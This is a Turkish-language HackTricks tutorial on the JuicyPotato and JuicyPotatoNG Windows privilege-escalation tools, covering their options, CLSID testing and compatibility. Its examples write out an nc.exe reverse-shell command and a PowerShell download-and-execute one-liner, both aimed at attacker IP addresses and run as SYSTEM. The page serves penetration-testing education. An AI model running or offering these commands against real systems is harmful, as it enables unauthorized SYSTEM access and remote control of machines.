# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato eski bir araçtır. Genellikle Windows 10 1803 / Windows Server 2016'ya kadar olan Windows sürümlerinde çalışır. Windows 10 1809 / Server 2019 ile birlikte sunulan Microsoft değişiklikleri özgün tekniği bozdu. Bu sürümler ve daha yenileri için PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato ve diğerleri gibi modern alternatifleri değerlendirin. Güncel seçenekler ve kullanım bilgileri için aşağıdaki sayfaya bakın.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (altın ayrıcalıkların kötüye kullanılması) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Biraz tatlandırılmış bir sürümü_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, biraz da güç katılmış hâli; yani **Windows Hizmet Hesaplarından NT'ye yönelik başka bir Yerel Ayrıcalık Yükseltme aracı AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>juicypotato'yu buradan indirebilirsiniz: [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Uyumluluk hakkında kısa notlar

- Geçerli bağlamda SeImpersonatePrivilege veya SeAssignPrimaryTokenPrivilege bulunduğunda Windows 10 1803 ve Windows Server 2016'ya kadar güvenilir şekilde çalışır.
- Windows 10 1809 / Windows Server 2019 ve sonraki sürümlerde Microsoft'un güvenlik sıkılaştırmaları nedeniyle çalışmaz. Bu sürümler için yukarıda bağlantısı verilen alternatifleri tercih edin.

### Özet <a href="#summary" id="summary"></a>

[**Juicy-Potato Readme'den**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) ve [varyantları](https://github.com/decoder-it/lonelypotato), ayrıcalık yükseltme zincirini şu temele dayanarak kullanır: [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [hizmeti](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) MiTM dinleyicisinin `127.0.0.1:6666` adresinde bulunması ve `SeImpersonate` veya `SeAssignPrimaryToken` ayrıcalıklarına sahip olmanız. Bir Windows derlemesini incelerken `BITS`'in bilerek devre dışı bırakıldığı ve `6666` numaralı bağlantı noktasının kullanımda olduğu bir kurulum bulduk.

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG)'yi silahlandırmaya karar verdik: **Juicy Potato'ya merhaba deyin**.

> Kuramsal açıklama için [Rotten Potato - Hizmet Hesaplarından SYSTEM'e Ayrıcalık Yükseltme](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) yazısına bakın ve bağlantı ile kaynak zincirini takip edin.<sup>[[4]](#references)</sup>

`BITS`'in yanı sıra, çeşitli COM sunucuları da kötüye kullanılabilir. Bunların yalnızca şu özelliklere sahip olması gerekir:

1. geçerli kullanıcı tarafından örneği oluşturulabilmeli; bu kullanıcı genellikle kimliğe bürünme ayrıcalıklarına sahip bir “hizmet kullanıcısıdır”
2. `IMarshal` arabirimini uygulamalı
3. yükseltilmiş bir kullanıcı (SYSTEM, Administrator, …) olarak çalışmalı

Bazı testlerin ardından çeşitli Windows sürümlerinde [ilgi çekici CLSID'lerden](http://ohpe.it/juicy-potato/CLSID/) oluşan kapsamlı bir liste elde edip test ettik.

### Sulu ayrıntılar <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato şunları yapmanıza olanak tanır:<sup>[[1]](#references)</sup>

- **Hedef CLSID** _istediğiniz herhangi bir CLSID'yi seçin._ [_Burada_](http://ohpe.it/juicy-potato/CLSID/) _listeyi işletim sistemine göre düzenlenmiş hâliyle bulabilirsiniz._
- **COM dinleme bağlantı noktası** _tercih ettiğiniz COM dinleme bağlantı noktasını tanımlayın (marshalled olarak sabit kodlanmış 6666 yerine)_
- **COM dinleme IP adresi** _sunucuyu herhangi bir IP'ye bağlayın_
- **İşlem oluşturma modu** _kimliğine bürünülen kullanıcının ayrıcalıklarına bağlı olarak şunlardan birini seçebilirsiniz:_
  - `CreateProcessWithToken` (`SeImpersonate` gerekir)
  - `CreateProcessAsUser` (`SeAssignPrimaryToken` gerekir)
  - `both`
- **Başlatılacak işlem** _istismar başarılı olursa bir yürütülebilir dosya veya betik başlatın_
- **İşlem bağımsız değişkeni** _başlatılan işlemin bağımsız değişkenlerini özelleştirin_
- **RPC sunucu adresi** _daha gizli bir yaklaşım için harici bir RPC sunucusunda kimlik doğrulaması yapabilirsiniz_
- **RPC sunucu bağlantı noktası** _harici bir sunucuda kimlik doğrulaması yapmak istiyorsanız ve güvenlik duvarı `135` numaralı bağlantı noktasını engelliyorsa kullanışlıdır…_
- **TEST modu** _esas olarak test amaçlıdır; örneğin CLSID'leri test etmek için. DCOM'u oluşturur ve belirtecin kullanıcısını yazdırır. Test için_ [_buraya bakın_](http://ohpe.it/juicy-potato/Test/)

### Kullanım <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Son düşünceler <a href="#final-thoughts" id="final-thoughts"></a>

[**juicy-potato Readme dosyasından**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Kullanıcının `SeImpersonate` veya `SeAssignPrimaryToken` ayrıcalıkları varsa, **SYSTEM** olursunuz.

Bu COM sunucularının tümünün kötüye kullanılmasını önlemek neredeyse imkânsızdır. Bu nesnelerin izinlerini `DCOMCNFG` aracılığıyla değiştirmeyi düşünebilirsiniz; ama bol şans, bu epey zorlu olacaktır.

Asıl çözüm, `* SERVICE` hesapları altında çalışan hassas hesapları ve uygulamaları korumaktır. `DCOM`'u durdurmak bu istismarı kesinlikle engeller, ancak temel işletim sistemi üzerinde ciddi bir etkiye yol açabilir.

Kaynak: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 ve sonrası)

JuicyPotatoNG, aşağıdakileri bir araya getirerek modern Windows'ta JuicyPotato tarzı yerel ayrıcalık yükseltmesini yeniden sunuyor:<sup>[[2]](#references)</sup>
- Eski, sabit kodlanmış 127.0.0.1:6666 dinleyicisini kullanmaktan kaçınmak için seçilen bir bağlantı noktasındaki yerel RPC sunucusuna DCOM OXID çözümlemesi.
- Gelen SYSTEM kimlik doğrulamasını yakalayıp kimliğine bürünmek için RpcImpersonateClient gerektirmeyen bir SSPI kancası; bu, yalnızca SeAssignPrimaryTokenPrivilege mevcut olduğunda CreateProcessAsUser kullanımını da mümkün kılar.
- DCOM etkinleştirme kısıtlamalarını aşmaya yönelik yöntemler (ör. PrintNotify / ActiveX Installer Service sınıflarını hedeflerken gereken eski INTERACTIVE grup üyeliği koşulu).

Önemli notlar (derlemeler arasında değişen davranış):<sup>[[2]](#references)</sup>
- Eylül 2022: İlk teknik, “INTERACTIVE yöntemi” kullanılarak desteklenen Windows 10/11 ve Server hedeflerinde çalışıyordu.
- Yazarların Ocak 2023 güncellemesi: Microsoft daha sonra INTERACTIVE yöntemini engelledi. Yazarların gönderisine göre, farklı bir CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) istismarı yeniden mümkün kılıyor, ancak yalnızca Windows 11 / Server 2022'de.

Temel kullanım (yardım bölümünde daha fazla seçenek bulunur):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Klasik JuicyPotato'nun yamalandığı Windows 10 1809 / Server 2019'u hedefliyorsanız, en üstte bağlantısı verilen alternatifleri (RoguePotato, PrintSpoofer, EfsPotato/GodPotato vb.) tercih edin. NG, derlemeye ve hizmet durumuna bağlı olarak bazı durumlarda işe yarayabilir.

## <span class="translation-source-anchor" id="examples"></span>Örnekler

Not: Deneyebileceğiniz CLSID'lerin listesi için [bu sayfayı](https://ohpe.it/juicy-potato/CLSID/) ziyaret edin.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>nc.exe ile ters kabuk alın

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Powershell ters bağlantısı

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Yeni bir CMD başlatın (RDP erişiminiz varsa)

![Powershell ters bağlantısı - Yeni bir CMD başlatın (RDP erişiminiz varsa): Yeni bir CMD başlatın (RDP erişiminiz varsa)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>CLSID sorunları

Çoğu zaman, JuicyPotato'nun kullandığı varsayılan CLSID **çalışmaz** ve istismar başarısız olur. Genellikle **çalışan bir CLSID** bulmak için birden fazla deneme gerekir. Belirli bir işletim sistemi için denenebilecek CLSID'lerin listesini edinmek üzere şu sayfayı ziyaret edin:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**CLSID'leri kontrol etme**

Öncelikle juicypotato.exe dışında bazı yürütülebilir dosyalara ihtiyacınız olacak.

[Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) dosyasını indirin ve PS oturumunuza yükleyin; ardından [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1) dosyasını indirip çalıştırın. Bu betik, test edilebilecek olası CLSID'lerin bir listesini oluşturur.

Ardından [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)dosyasını indirin (CLSID listesine ve juicypotato yürütülebilir dosyasına giden yolları değiştirin) ve çalıştırın. Tüm CLSID'leri tek tek denemeye başlayacaktır; **bağlantı noktası numarası değiştiğinde CLSID'nin işe yaradığını anlayabilirsiniz**.

İşe yarayan CLSID'leri **-c parametresini kullanarak** **kontrol edin**

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Juicy Potato README'si (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [JuicyPotato'ya ikinci bir şans vermek: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato proje sayfası (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Hizmet Hesaplarından SYSTEM'e Ayrıcalık Yükseltme](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
